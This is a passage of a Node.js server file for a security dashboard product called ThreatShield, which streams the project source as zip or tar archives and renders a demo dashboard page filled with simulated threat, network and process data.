/**
 * 🌐 Anti-Hacker — Landing & Download Server
 * Run: node landing-server.js   (or PORT=8899 node landing-server.js)
 */
const http = require('http');
const fs = require('fs');
const path = require('path');
const { spawn, execSync } = require('child_process');
const os = require('os');

const PORT = process.env.LANDING_PORT || process.env.PORT || 7777;
const ROOT = __dirname;
const APP_NAME = 'anti-hacker';

let pkg = { name: APP_NAME, version: '0.0.0', description: '' };
try { pkg = JSON.parse(fs.readFileSync(path.join(ROOT, 'package.json'), 'utf8')); } catch {}

const EXCLUDE = [
    'node_modules', '.git', '.env', '.env.local',
    'data', 'logs', 'cache', 'reports', 'compliance-reports', 'auto-test',
    '*.log', '*.pid', '*.sock',
    '*.backup', '*.bak', '*.backup_*', 'server-backup-*.js', 'server-enterprise-backup.js', 'server-*.js.backup*', '*.backup_proxy*', '*.backup_simulator*', '*.backup_cpu*',
    '*.swp', '*.swo', '.DS_Store', 'package-lock.json',
    '.claude', '.vscode', '.idea', 'tmp', '*.zip', '*.tar.gz'
];

function streamSourceZip(res) {
    const args = ['-r', '-q', '-', '.', '-x'];
    EXCLUDE.forEach(p => args.push(`./${p}/*`, `./${p}`, p));
    const zip = spawn('zip', args, { cwd: ROOT });
    res.writeHead(200, {
        'Content-Type': 'application/zip',
        'Content-Disposition': `attachment; filename="${APP_NAME}-${pkg.version}.zip"`,
        'Cache-Control': 'no-cache'
    });
    zip.stdout.pipe(res);
    zip.stderr.on('data', d => console.error('[zip]', d.toString()));
    zip.on('error', (e) => { console.error('zip error', e); try { res.end(); } catch {} });
}

function streamSourceTarGz(res) {
    const ex = [];
    EXCLUDE.forEach(p => ex.push('--exclude', p));
    const tar = spawn('tar', ['-czf', '-', ...ex, '.'], { cwd: ROOT });
    res.writeHead(200, {
        'Content-Type': 'application/gzip',
        'Content-Disposition': `attachment; filename="${APP_NAME}-${pkg.version}.tar.gz"`,
        'Cache-Control': 'no-cache'
    });
    tar.stdout.pipe(res);
    tar.stderr.on('data', d => console.error('[tar]', d.toString()));
}

let cachedSize = null, cachedSizeAt = 0;
function getSourceSize() {
    if (cachedSize && Date.now() - cachedSizeAt < 60000) return cachedSize;
    try {
        const excl = EXCLUDE.map(p => `--exclude='${p}'`).join(' ');
        const out = execSync(`du -sh ${excl} . 2>/dev/null | tail -1 | awk '{print $1}'`, { cwd: ROOT, encoding: 'utf8' }).trim();
        cachedSize = out || '—';
    } catch { cachedSize = '—'; }
    cachedSizeAt = Date.now();
    return cachedSize;
}

function getFeatureCount() {
    try {
        const r = fs.readFileSync(path.join(ROOT, 'README.md'), 'utf8');
        return (r.match(/^- /gm) || []).length;
    } catch { return 0; }
}

function getLocalIP() {
    const ifaces = os.networkInterfaces();
    for (const name of Object.keys(ifaces)) {
        for (const i of ifaces[name]) {
            if (i.family === 'IPv4' && !i.internal) return i.address;
        }
    }
    return '0.0.0.0';
}


// ───── Demo Dashboard (simulate ของจริง — ข้อมูลปลอม + หลายเมนู)
function renderDemo() {
    const NAV = [
    ['__sec','','OVERVIEW'],
    ['dashboard','📊','Dashboard'],
    ['threats','🛡️','Threat Detection',12],
    ['network','🌐','Network'],
    ['threat-map','🗺️','Threat Map'],
    ['__sec','','SECURITY'],
    ['firewall','🔥','Firewall'],
    ['ssl','🔒','SSL Monitor'],
    ['vuln','🐛','Vulnerability Scan'],
    ['mitre','🎯','MITRE ATT&CK'],
    ['edr','🛡️','EDR'],
    ['__sec','','SYSTEM'],
    ['processes','⚙️','Processes'],
    ['logs','📜','Logs'],
    ['file-monitor','📁','File Monitor'],
    ['rootkit','👻','Rootkit Detection'],
    ['containers','📦','Containers'],
    ['__sec','','ENTERPRISE'],
    ['compliance','📋','Compliance'],
    ['ai','🤖','AI Assistant'],
    ['ai-insights','💡','AI Insights'],
    ['playbooks','📖','Playbooks'],
    ['auto-response','⚡','Auto Response'],
    ['__sec','','MANAGEMENT ⚙️'],
    ['audit-logs','📋','Audit Logs'],
    ['reports','📑','Reports'],
    ['analytics','📊','Analytics'],
    ['settings','⚙️','Settings'],
    ['__sec','','FLEET MANAGEMENT 🌐'],
    ['multi-server','🖥️','Multi-Server'],
    ['agents','📡','Agents'],
    ['agent-health','💚','Agent Health'],
    ['__sec','','SECURITY ANALYTICS 📈'],
    ['security-score','💯','Security Score'],
    ['threat-trends','📈','Threat Trends'],
    ['siem','📊','SIEM'],
    ['sec-intel','📊','Security Intelligence'],
    ['__sec','','NOTIFICATIONS 🔔'],
    ['alerts','🔔','Alerts',23],
    ['telegram','📱','Telegram Alerts'],
    ['email-alerts','📧','Email Alerts'],
    ['__sec','','MONITORING 🔐'],
    ['honeypot','🍯','Honeypot'],
    ['deception','🎭','Deception'],
    ['threat-feed','🌐','Threat Feed'],
    ['threat-intel','🌐','Threat Intel'],
    ['__sec','','ADVANCED 🚀'],
    ['isolation','🔒','Isolation'],
    ['memory-scan','🧠','Memory Scan'],
    ['behavioral','👁️','Behavioral Analysis'],
    ['updates','🔄','Updates'],
    ['__sec','','UNIQUE 🌟'],
    ['threat-hunt','🎯','Threat Hunting'],
    ['attack-sim','🎯','Attack Simulator'],
    ['forensics','🔬','Forensics'],
    ['__agent','','Agent Active']
  ];
    const navHtml = NAV.map(function(it,i){
    var id=it[0], ic=it[1], lb=it[2], badge=it[3];
    if(id==='__sec') return '<div class="nav-section">'+lb+'</div>';
    if(id==='__agent') return '<div class="nav-agent"><span class="agent-dot"></span>'+lb+'</div>';
    var b = badge ? '<span class="nav-badge">'+badge+'</span>' : '';
    return '<a class="nav-item" data-page="'+id+'" onclick="showPage(\''+id+'\',event)"><span class="nav-icon">'+ic+'</span><span>'+lb+'</span>'+b+'</a>';
  }).join('');

    return `<!DOCTYPE html>
<html lang="th">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>🛡️ ThreatShield Demo — Anti-Hacker Dashboard Preview</title>
<style>
:root{
  --bg-dark:#0d1117;--bg-card:#161b22;--bg-hover:#21262d;--bg-input:#0d1117;
  --border:#30363d;--text:#e6edf3;--text-dim:#8b949e;
  --accent:#58a6ff;--success:#3fb950;--warning:#d29922;--danger:#f85149;
  --purple:#a371f7;--cyan:#39c5cf;
}
*{box-sizing:border-box;margin:0;padding:0}
body{font-family:-apple-system,'Segoe UI','Sarabun',sans-serif;background:var(--bg-dark);color:var(--text);min-height:100vh;font-size:14px}
.demo-banner{background:linear-gradient(90deg,#d29922,#f85149,#a371f7);color:#fff;padding:14px 20px;text-align:center;font-weight:600;font-size:14px;display:flex;justify-content:center;align-items:center;gap:18px;flex-wrap:wrap;position:sticky;top:0;z-index:100;box-shadow:0 4px 14px rgba(0,0,0,.4);border-bottom:2px solid rgba(255,255,255,.15)}
.demo-banner .pulse{display:inline-block;width:10px;height:10px;background:#fff;border-radius:50%;box-shadow:0 0 0 0 rgba(255,255,255,.7);animation:bnpulse 1.5s infinite}
@keyframes bnpulse{0%{box-shadow:0 0 0 0 rgba(255,255,255,.7)}70%{box-shadow:0 0 0 10px rgba(255,255,255,0)}100%{box-shadow:0 0 0 0 rgba(255,255,255,0)}}
.demo-banner a{background:rgba(0,0,0,.35);color:#fff;padding:7px 16px;border-radius:6px;text-decoration:none;border:1px solid rgba(255,255,255,.35);font-size:13px;transition:.15s}
.demo-banner a:hover{background:#fff;color:#d29922}
.demo-banner a.cta{background:#fff;color:#d29922;font-weight:700}
.demo-banner a.cta:hover{background:#0d1117;color:#fff;border-color:#fff}

/* Install section in demo */
.install-section{background:linear-gradient(135deg,#0d1b2a,#161b22);border:2px solid var(--accent);border-radius:14px;padding:32px;margin-top:32px;position:relative;overflow:hidden}
.install-section::before{content:"";position:absolute;top:-50%;right:-20%;width:400px;height:400px;background:radial-gradient(circle,rgba(88,166,255,.15),transparent 60%);pointer-events:none}
.install-section h2{font-size:24px;margin-bottom:6px;color:#fff}
.install-section .lead{color:var(--text-dim);font-size:14px;margin-bottom:24px;max-width:620px}
.install-grid{display:grid;grid-template-columns:repeat(auto-fit,minmax(260px,1fr));gap:14px;margin-bottom:24px;position:relative}
.req-card{background:rgba(13,17,23,.6);border:1px solid var(--border);padding:14px 16px;border-radius:8px}
.req-card h4{font-size:13px;margin-bottom:8px;color:var(--accent);display:flex;align-items:center;gap:6px}
.req-card ul{font-size:12px;color:var(--text-dim);list-style:none;padding:0;line-height:1.7}
.req-card ul li::before{content:"▸ ";color:var(--success)}
.steps{display:flex;flex-direction:column;gap:14px;position:relative}
.step{display:grid;grid-template-columns:42px 1fr;gap:14px;align-items:start}
.step-num{width:32px;height:32px;border-radius:50%;background:var(--accent);color:#fff;display:flex;align-items:center;justify-content:center;font-weight:700;font-size:14px;margin-top:4px}
.step-body h4{font-size:14px;margin-bottom:4px;color:#fff}
.step-body p{font-size:12px;color:var(--text-dim);margin-bottom:6px}
.cmd-box{background:#010409;border:1px solid #30363d;border-radius:6px;padding:10px 14px;font-family:ui-monospace,Menlo,monospace;font-size:12px;color:#7ee787;display:flex;justify-content:space-between;align-items:center;gap:10px;overflow-x:auto;white-space:nowrap}
.cmd-box code{flex:1;color:#7ee787}
.cmd-copy{background:var(--bg-card);border:1px solid var(--border);color:var(--text);padding:4px 10px;border-radius:4px;font-size:11px;cursor:pointer;white-space:nowrap}
.cmd-copy:hover{border-color:var(--accent);color:var(--accent)}
.cmd-copy.ok{background:var(--success);color:#fff;border-color:var(--success)}
.install-section .actions{display:flex;gap:10px;flex-wrap:wrap;margin-top:24px;padding-top:20px;border-top:1px solid var(--border)}
.layout{display:grid;grid-template-columns:240px 1fr;min-height:calc(100vh - 40px)}
.sidebar{background:var(--bg-card);border-right:1px solid var(--border);padding:20px 0;position:sticky;top:40px;height:calc(100vh - 40px);overflow-y:auto}
.brand{padding:0 20px 20px;border-bottom:1px solid var(--border);margin-bottom:16px}
.brand h1{font-size:18px;font-weight:800;background:linear-gradient(135deg,#58a6ff,#a371f7);-webkit-background-clip:text;-webkit-text-fill-color:transparent;background-clip:text}
.brand p{font-size:11px;color:var(--text-dim);margin-top:2px}
.nav-item{display:flex;align-items:center;gap:12px;padding:10px 20px;color:var(--text-dim);cursor:pointer;border-left:3px solid transparent;transition:all .15s;text-decoration:none}
.nav-item:hover{background:var(--bg-hover);color:var(--text)}
.nav-item.active{background:var(--bg-hover);color:var(--accent);border-left-color:var(--accent)}
.nav-icon{font-size:18px}.nav-label{font-size:13.5px;font-weight:500}
.main{padding:24px 32px;overflow-y:auto}
.page{display:none}.page.active{display:block;animation:fadeIn .25s}
@keyframes fadeIn{from{opacity:0;transform:translateY(6px)}to{opacity:1;transform:none}}
.page-header{display:flex;justify-content:space-between;align-items:center;margin-bottom:24px;flex-wrap:wrap;gap:12px}
.page-title{font-size:24px;font-weight:700}
.page-title .live{display:inline-flex;align-items:center;gap:6px;font-size:12px;background:var(--success);color:#fff;padding:3px 10px;border-radius:12px;margin-left:10px;vertical-align:middle}
.live-dot{width:8px;height:8px;background:#fff;border-radius:50%;animation:pulse 1.5s infinite}
@keyframes pulse{0%,100%{opacity:1}50%{opacity:.4}}
.btn{background:var(--bg-hover);color:var(--text);border:1px solid var(--border);padding:8px 16px;border-radius:6px;cursor:pointer;font-size:13px;font-weight:500;display:inline-flex;align-items:center;gap:6px;text-decoration:none}
.btn:hover{background:var(--accent);border-color:var(--accent);color:#fff}
.btn-primary{background:var(--accent);border-color:var(--accent);color:#fff}
.btn-danger{background:var(--danger);border-color:var(--danger);color:#fff}
.btn-success{background:var(--success);border-color:var(--success);color:#fff}
.stats{display:grid;grid-template-columns:repeat(auto-fit,minmax(200px,1fr));gap:16px;margin-bottom:24px}
.stat-card{background:var(--bg-card);border:1px solid var(--border);border-radius:10px;padding:18px;position:relative;overflow:hidden}
.stat-card::before{content:'';position:absolute;top:0;left:0;right:0;height:3px;background:var(--accent)}
.stat-card.danger::before{background:var(--danger)}
.stat-card.warning::before{background:var(--warning)}
.stat-card.success::before{background:var(--success)}
.stat-card.purple::before{background:var(--purple)}
.stat-icon{font-size:24px;opacity:.6;float:right}
.stat-value{font-size:32px;font-weight:800;margin:6px 0 2px}
.stat-label{font-size:12px;color:var(--text-dim);text-transform:uppercase;letter-spacing:.5px}
.stat-trend{font-size:11px;margin-top:8px;color:var(--success)}
.stat-trend.down{color:var(--danger)}
.grid-2{display:grid;grid-template-columns:2fr 1fr;gap:20px;margin-bottom:24px}
@media(max-width:1100px){.grid-2{grid-template-columns:1fr}}
.card{background:var(--bg-card);border:1px solid var(--border);border-radius:10px;padding:20px;margin-bottom:20px}
.card-header{display:flex;justify-content:space-between;align-items:center;margin-bottom:16px;padding-bottom:12px;border-bottom:1px solid var(--border)}
.card-title{font-size:15px;font-weight:600}
.card-action{font-size:12px;color:var(--accent);cursor:pointer;text-decoration:none}
table{width:100%;border-collapse:collapse;font-size:13px}
th{text-align:left;padding:10px 8px;color:var(--text-dim);font-weight:600;font-size:11px;text-transform:uppercase;letter-spacing:.5px;border-bottom:1px solid var(--border)}
td{padding:12px 8px;border-bottom:1px solid var(--border)}
tr:last-child td{border-bottom:0}
tr:hover{background:var(--bg-hover)}
.tag{display:inline-block;padding:3px 8px;border-radius:4px;font-size:11px;font-weight:600}
.tag.danger{background:rgba(248,81,73,.15);color:#f85149}
.tag.warning{background:rgba(210,153,34,.15);color:#d29922}
.tag.success{background:rgba(63,185,80,.15);color:#3fb950}
.tag.info{background:rgba(88,166,255,.15);color:#58a6ff}
.tag.purple{background:rgba(163,113,247,.15);color:#a371f7}
.mono{font-family:'JetBrains Mono','Consolas',monospace;font-size:12px}
.threat-list{display:flex;flex-direction:column;gap:10px;max-height:380px;overflow-y:auto}
.threat-item{display:flex;align-items:flex-start;gap:12px;padding:10px;background:var(--bg-input);border-radius:8px;border-left:3px solid var(--danger)}
.threat-item.warn{border-left-color:var(--warning)}
.threat-item.info{border-left-color:var(--accent)}
.threat-item.ok{border-left-color:var(--success)}
.threat-icon{font-size:20px;margin-top:2px}
.threat-body{flex:1}
.threat-title{font-weight:600;font-size:13px;margin-bottom:3px}
.threat-meta{font-size:11px;color:var(--text-dim)}
.chart-container{height:250px;position:relative;display:flex;align-items:flex-end;gap:6px;padding:10px 0}
.bar{flex:1;background:linear-gradient(180deg,var(--accent),rgba(88,166,255,.3));border-radius:4px 4px 0 0;position:relative;min-height:8px;transition:all .3s;cursor:pointer}
.bar:hover{background:linear-gradient(180deg,var(--purple),rgba(163,113,247,.3))}
.bar.danger{background:linear-gradient(180deg,var(--danger),rgba(248,81,73,.3))}
.bar.warning{background:linear-gradient(180deg,var(--warning),rgba(210,153,34,.3))}
.bar::after{content:attr(data-v);position:absolute;top:-20px;left:50%;transform:translateX(-50%);font-size:10px;color:var(--text-dim);opacity:0;transition:opacity .2s}
.bar:hover::after{opacity:1}
.feature-grid{display:grid;grid-template-columns:repeat(auto-fit,minmax(280px,1fr));gap:14px}
.feature-row{display:flex;justify-content:space-between;align-items:center;padding:12px 14px;background:var(--bg-input);border-radius:6px;border:1px solid var(--border)}
.feature-name{display:flex;align-items:center;gap:10px;font-size:13px}
.toggle{width:36px;height:20px;background:var(--success);border-radius:10px;position:relative;cursor:pointer}
.toggle.off{background:var(--border)}
.toggle::after{content:'';position:absolute;top:2px;right:2px;width:16px;height:16px;background:#fff;border-radius:50%;transition:all .2s}
.toggle.off::after{right:auto;left:2px}
.cta-box{background:linear-gradient(135deg,rgba(88,166,255,.1),rgba(163,113,247,.1));border:1px solid var(--accent);border-radius:12px;padding:24px;text-align:center;margin-top:24px}
.cta-box h3{font-size:18px;margin-bottom:8px}
.cta-box p{color:var(--text-dim);font-size:13px;margin-bottom:16px}
.cta-box .btn{margin:4px}
.log-line{font-family:'JetBrains Mono',monospace;font-size:12px;padding:6px 10px;border-bottom:1px solid var(--border);display:flex;gap:12px;align-items:flex-start}
.log-line:hover{background:var(--bg-hover)}
.log-time{color:var(--text-dim);min-width:140px}
.log-level{min-width:60px;font-weight:700}
.log-level.info{color:var(--accent)}.log-level.warn{color:var(--warning)}.log-level.err{color:var(--danger)}.log-level.ok{color:var(--success)}
.progress{height:8px;background:var(--bg-input);border-radius:4px;overflow:hidden;margin-top:6px}
.progress-bar{height:100%;background:linear-gradient(90deg,var(--accent),var(--purple));transition:width .4s}
.progress-bar.danger{background:linear-gradient(90deg,var(--warning),var(--danger))}
.progress-bar.success{background:linear-gradient(90deg,var(--success),var(--cyan))}
.kbd{background:var(--bg-input);border:1px solid var(--border);border-radius:4px;padding:2px 6px;font-family:monospace;font-size:11px}
.input-row{display:flex;gap:10px;margin-bottom:12px;flex-wrap:wrap}
.input-row input,.input-row select{background:var(--bg-input);border:1px solid var(--border);color:var(--text);padding:8px 12px;border-radius:6px;font-size:13px;flex:1;min-width:200px}
.input-row input:focus{border-color:var(--accent);outline:none}
.dot{width:8px;height:8px;border-radius:50%;display:inline-block;margin-right:6px}
.dot.green{background:var(--success);box-shadow:0 0 8px var(--success)}
.dot.red{background:var(--danger);box-shadow:0 0 8px var(--danger)}
.dot.yellow{background:var(--warning)}

    .sidebar { overflow-y:auto; max-height:100vh; }
    .nav-section { font-size:10px; font-weight:700; color:var(--text-dim); letter-spacing:1px; padding:14px 16px 6px; text-transform:uppercase; opacity:.7; }
    .nav-section:first-child { padding-top:8px; }
    .nav-item { position:relative; }
    .nav-badge { position:absolute; right:12px; top:50%; transform:translateY(-50%); background:var(--danger); color:#fff; font-size:10px; font-weight:700; padding:2px 6px; border-radius:10px; min-width:18px; text-align:center; }
    .nav-item.dim { display:none; }
    .nav-search { padding:8px 12px; }
    .nav-search input { width:100%; background:var(--bg-input); border:1px solid var(--border); color:var(--text); padding:6px 10px; border-radius:6px; font-size:12px; outline:none; }
    .nav-search input:focus { border-color:var(--accent); }
    .nav-agent { display:flex; align-items:center; gap:8px; padding:10px 16px; margin:8px 12px; background:rgba(46,160,67,.12); border:1px solid rgba(46,160,67,.3); border-radius:6px; font-size:12px; font-weight:600; color:var(--success); }
    .agent-dot { width:8px; height:8px; border-radius:50%; background:var(--success); box-shadow:0 0 0 0 rgba(46,160,67,.6); animation:pulse-dot 2s infinite; }
    @keyframes pulse-dot { 0%{box-shadow:0 0 0 0 rgba(46,160,67,.6);} 70%{box-shadow:0 0 0 8px rgba(46,160,67,0);} 100%{box-shadow:0 0 0 0 rgba(46,160,67,0);} }
  </style>
</head>
<body>

<div class="demo-banner">
  <span><span class="pulse"></span> <b>DEMO PREVIEW</b> — หน้านี้คือ <u>ตัวอย่างหน้าตา</u> เท่านั้น · ข้อมูลทั้งหมดจำลอง · ปุ่มต่าง ๆ ไม่ทำงานจริง</span>
  <a href="#install-now" onclick="document.getElementById('install-now').scrollIntoView({behavior:'smooth'});return false;" class="cta">📥 วิธีติดตั้งของจริง</a>
  <a href="/">← หน้าหลัก</a>
</div>

<div class="layout">
  <aside class="sidebar">
    <div class="brand">
      <h1>🛡️ ThreatShield</h1>
      <p>Enterprise Security · v5.3.0</p>
    </div><div class="nav-search"><input id="navSearch" placeholder="🔍 Search menu..."></div>
    ${navHtml}
  </aside>

  <main class="main">

    <!-- ===================== DASHBOARD ===================== -->
    <div class="page active" data-page="dashboard">
      <div class="page-header">
        <div>
          <h2 class="page-title">Security Dashboard <span class="live"><span class="live-dot"></span>LIVE</span></h2>
          <p style="color:var(--text-dim);font-size:13px;margin-top:4px">Real-time threat monitoring · Last updated: just now</p>
        </div>
        <div><button class="btn">🔄 Refresh</button> <button class="btn btn-primary">🚨 Run Scan</button></div>
      </div>
      <div class="stats">
        <div class="stat-card danger"><span class="stat-icon">⚠️</span><div class="stat-value" style="color:var(--danger)">23</div><div class="stat-label">Active Threats</div><div class="stat-trend down">↑ 12% จาก 24 ชม.ก่อน</div></div>
        <div class="stat-card warning"><span class="stat-icon">🚫</span><div class="stat-value" style="color:var(--warning)">147</div><div class="stat-label">Blocked IPs</div><div class="stat-trend">↑ 8 IP ใหม่ในชั่วโมงนี้</div></div>
        <div class="stat-card danger"><span class="stat-icon">🔓</span><div class="stat-value" style="color:var(--danger)">1,829</div><div class="stat-label">Brute Force</div><div class="stat-trend down">↑ 34% (SSH)</div></div>
        <div class="stat-card success"><span class="stat-icon">✅</span><div class="stat-value" style="color:var(--success)">847</div><div class="stat-label">Scans Done</div><div class="stat-trend">100% uptime</div></div>
        <div class="stat-card purple"><span class="stat-icon">🤖</span><div class="stat-value" style="color:var(--purple)">312</div><div class="stat-label">AI Analyses</div><div class="stat-trend">GPT-4o · 99.2%</div></div>
        <div class="stat-card"><span class="stat-icon">🍯</span><div class="stat-value" style="color:var(--accent)">58</div><div class="stat-label">Honeypot</div><div class="stat-trend">12 attackers</div></div>
      </div>
      <div class="grid-2">
        <div class="card" style="margin-bottom:0">
          <div class="card-header"><span class="card-title">📈 Threat Activity (24h)</span><a class="card-action">View Details →</a></div>
          <div class="chart-container">
            ${[30,45,25,60,80,55,90,75,40,65,85,95,70,50,35,55,78,88,65,42,58,72,48,38].map(h=>`<div class="bar" style="height:${h}%" data-v="${Math.round(h*0.4)}"></div>`).join('')}
          </div>
          <div style="display:flex;justify-content:space-between;font-size:10px;color:var(--text-dim);margin-top:8px"><span>00:00</span><span>06:00</span><span>12:00</span><span>18:00</span><span>now</span></div>
        </div>
        <div class="card" style="margin-bottom:0">
          <div class="card-header"><span class="card-title">🚨 Recent Threats</span><a class="card-action">All →</a></div>
          <div class="threat-list">
            <div class="threat-item"><span class="threat-icon">🔴</span><div class="threat-body"><div class="threat-title">SSH Brute Force</div><div class="threat-meta">From <span class="mono">185.220.101.42</span> · 234 attempts · 2m ago</div></div></div>
            <div class="threat-item warn"><span class="threat-icon">⚠️</span><div class="threat-body"><div class="threat-title">Suspicious Process</div><div class="threat-meta"><span class="mono">xmrig</span> · CPU 87% · PID 23451 · 5m ago</div></div></div>
            <div class="threat-item"><span class="threat-icon">🔴</span><div class="threat-body"><div class="threat-title">Port Scan Detected</div><div class="threat-meta">From <span class="mono">45.155.91.18</span> · 1,247 ports · 12m ago</div></div></div>
            <div class="threat-item info"><span class="threat-icon">🍯</span><div class="threat-body"><div class="threat-title">Honeypot Triggered</div><div class="threat-meta">SSH creds: root:admin123 · 15m ago</div></div></div>
            <div class="threat-item warn"><span class="threat-icon">⚠️</span><div class="threat-body"><div class="threat-title">File Integrity Alert</div><div class="threat-meta"><span class="mono">/etc/passwd</span> modified · 23m ago</div></div></div>
            <div class="threat-item"><span class="threat-icon">🔴</span><div class="threat-body"><div class="threat-title">SQL Injection Attempt</div><div class="threat-meta">From <span class="mono">192.241.220.44</span> · /api/login · 31m ago</div></div></div>
          </div>
        </div>
      </div>
    </div>

    <!-- ===================== THREATS ===================== -->
    <div class="page" data-page="threats">
      <div class="page-header"><h2 class="page-title">⚠️ Threats <span class="live"><span class="live-dot"></span>LIVE</span></h2>
        <div><button class="btn">📥 Export CSV</button> <button class="btn btn-danger">🚨 Block All</button></div>
      </div>
      <div class="stats">
        <div class="stat-card danger"><div class="stat-value" style="color:var(--danger)">23</div><div class="stat-label">Active Now</div></div>
        <div class="stat-card warning"><div class="stat-value" style="color:var(--warning)">156</div><div class="stat-label">Today</div></div>
        <div class="stat-card"><div class="stat-value">2,847</div><div class="stat-label">This Week</div></div>
        <div class="stat-card success"><div class="stat-value" style="color:var(--success)">98.4%</div><div class="stat-label">Auto-Blocked</div></div>
      </div>
      <div class="card">
        <div class="card-header"><span class="card-title">🚨 All Detected Threats</span></div>
        <div class="input-row"><input placeholder="🔍 Search threats..."><select><option>All Severities</option><option>Critical</option><option>High</option><option>Medium</option></select><select><option>All Types</option><option>Brute Force</option><option>Malware</option><option>SQLi</option></select></div>
        <table><thead><tr><th>Severity</th><th>Type</th><th>Source IP</th><th>Target</th><th>Detected</th><th>AI Score</th><th>Status</th><th>Action</th></tr></thead><tbody>
          <tr><td><span class="tag danger">CRITICAL</span></td><td>SSH Brute Force</td><td class="mono">185.220.101.42</td><td>port 22</td><td>2m ago</td><td><span class="tag purple">0.97</span></td><td><span class="tag danger">BLOCKED</span></td><td><a class="card-action">View →</a></td></tr>
          <tr><td><span class="tag danger">CRITICAL</span></td><td>Cryptominer (xmrig)</td><td class="mono">localhost</td><td>PID 23451</td><td>5m ago</td><td><span class="tag purple">0.94</span></td><td><span class="tag warning">QUARANTINED</span></td><td><a class="card-action">Kill →</a></td></tr>
          <tr><td><span class="tag warning">HIGH</span></td><td>Port Scan</td><td class="mono">45.155.91.18</td><td>1,247 ports</td><td>12m ago</td><td><span class="tag purple">0.89</span></td><td><span class="tag danger">BLOCKED</span></td><td><a class="card-action">View →</a></td></tr>
          <tr><td><span class="tag warning">HIGH</span></td><td>SQL Injection</td><td class="mono">192.241.220.44</td><td>/api/login</td><td>31m ago</td><td><span class="tag purple">0.82</span></td><td><span class="tag danger">BLOCKED</span></td><td><a class="card-action">View →</a></td></tr>
          <tr><td><span class="tag warning">MEDIUM</span></td><td>FIM Violation</td><td class="mono">localhost</td><td>/etc/passwd</td><td>23m ago</td><td><span class="tag purple">0.71</span></td><td><span class="tag warning">REVIEW</span></td><td><a class="card-action">View →</a></td></tr>
          <tr><td><span class="tag info">LOW</span></td><td>Anomaly</td><td class="mono">10.0.0.5</td><td>outbound</td><td>45m ago</td><td><span class="tag purple">0.65</span></td><td><span class="tag info">MONITOR</span></td><td><a class="card-action">View →</a></td></tr>
          <tr><td><span class="tag warning">HIGH</span></td><td>WordPress Brute</td><td class="mono">5.188.10.156</td><td>/wp-login.php</td><td>3h ago</td><td><span class="tag purple">0.85</span></td><td><span class="tag danger">BLOCKED</span></td><td><a class="card-action">View →</a></td></tr>
        </tbody></table>
      </div>
    </div>

    <!-- ===================== NETWORK ===================== -->
    <div class="page" data-page="network">
      <div class="page-header"><h2 class="page-title">🌐 Network Connections</h2><div><button class="btn">🔄 Refresh</button> <button class="btn">📊 Topology</button></div></div>
      <div class="stats">
        <div class="stat-card success"><div class="stat-value" style="color:var(--success)">42</div><div class="stat-label">Established</div></div>
        <div class="stat-card"><div class="stat-value">8</div><div class="stat-label">Listening</div></div>
        <div class="stat-card warning"><div class="stat-value" style="color:var(--warning)">15</div><div class="stat-label">TIME_WAIT</div></div>
        <div class="stat-card"><div class="stat-value">65</div><div class="stat-label">Total</div></div>
      </div>
      <div class="card">
        <div class="card-header"><span class="card-title">🔌 Active Connections</span></div>
        <table><thead><tr><th>Proto</th><th>Local</th><th>Remote</th><th>Country</th><th>State</th><th>Process</th><th>Bytes</th></tr></thead><tbody>
          <tr><td>tcp</td><td class="mono">0.0.0.0:22</td><td class="mono">203.150.45.12:54231</td><td>🇹🇭 Thailand</td><td><span class="tag success">ESTABLISHED</span></td><td>sshd</td><td>2.4 MB</td></tr>
          <tr><td>tcp</td><td class="mono">0.0.0.0:443</td><td class="mono">142.250.185.46:443</td><td>🇺🇸 USA</td><td><span class="tag success">ESTABLISHED</span></td><td>nginx</td><td>458 KB</td></tr>
          <tr><td>tcp</td><td class="mono">0.0.0.0:3306</td><td class="mono">10.0.0.15:38422</td><td>🏠 LAN</td><td><span class="tag success">ESTABLISHED</span></td><td>mysqld</td><td>12.8 MB</td></tr>
          <tr><td>tcp</td><td class="mono">0.0.0.0:80</td><td class="mono">185.220.101.42:33812</td><td>🇩🇪 Germany</td><td><span class="tag danger">SUSPICIOUS</span></td><td>nginx</td><td>3.2 KB</td></tr>
          <tr><td>tcp</td><td class="mono">0.0.0.0:6379</td><td class="mono">45.155.91.18:54322</td><td>🇷🇺 Russia</td><td><span class="tag danger">BLOCKED</span></td><td>redis</td><td>0 B</td></tr>
          <tr><td>udp</td><td class="mono">0.0.0.0:53</td><td class="mono">8.8.8.8:53</td><td>🇺🇸 Google</td><td><span class="tag info">ACTIVE</span></td><td>systemd-resolve</td><td>148 KB</td></tr>
          <tr><td>tcp</td><td class="mono">0.0.0.0:7777</td><td class="mono">*:*</td><td>—</td><td><span class="tag info">LISTEN</span></td><td>node</td><td>—</td></tr>
        </tbody></table>
      </div>
      <div class="card">
        <div class="card-header"><span class="card-title">🌍 Top Countries (last 24h)</span></div>
        <div style="display:grid;gap:10px">
          <div><div style="display:flex;justify-content:space-between;font-size:13px;margin-bottom:4px"><span>🇨🇳 China</span><span class="mono">1,847 reqs</span></div><div class="progress"><div class="progress-bar danger" style="width:85%"></div></div></div>
          <div><div style="display:flex;justify-content:space-between;font-size:13px;margin-bottom:4px"><span>🇷🇺 Russia</span><span class="mono">1,234 reqs</span></div><div class="progress"><div class="progress-bar danger" style="width:62%"></div></div></div>
          <div><div style="display:flex;justify-content:space-between;font-size:13px;margin-bottom:4px"><span>🇺🇸 USA</span><span class="mono">892 reqs</span></div><div class="progress"><div class="progress-bar" style="width:48%"></div></div></div>
          <div><div style="display:flex;justify-content:space-between;font-size:13px;margin-bottom:4px"><span>🇹🇭 Thailand</span><span class="mono">654 reqs</span></div><div class="progress"><div class="progress-bar success" style="width:35%"></div></div></div>
          <div><div style="display:flex;justify-content:space-between;font-size:13px;margin-bottom:4px"><span>🇩🇪 Germany</span><span class="mono">412 reqs</span></div><div class="progress"><div class="progress-bar" style="width:22%"></div></div></div>
        </div>
      </div>
    </div>

    <!-- ===================== PROCESSES ===================== -->
    <div class="page" data-page="processes">
      <div class="page-header"><h2 class="page-title">⚙️ Processes</h2><div><button class="btn">🔄 Refresh</button> <button class="btn btn-danger">☠️ Kill Suspicious</button></div></div>
      <div class="stats">
        <div class="stat-card"><div class="stat-value">187</div><div class="stat-label">Total Processes</div></div>
        <div class="stat-card warning"><div class="stat-value" style="color:var(--warning)">3</div><div class="stat-label">High CPU (&gt;50%)</div></div>
        <div class="stat-card warning"><div class="stat-value" style="color:var(--warning)">5</div><div class="stat-label">High Mem (&gt;500MB)</div></div>
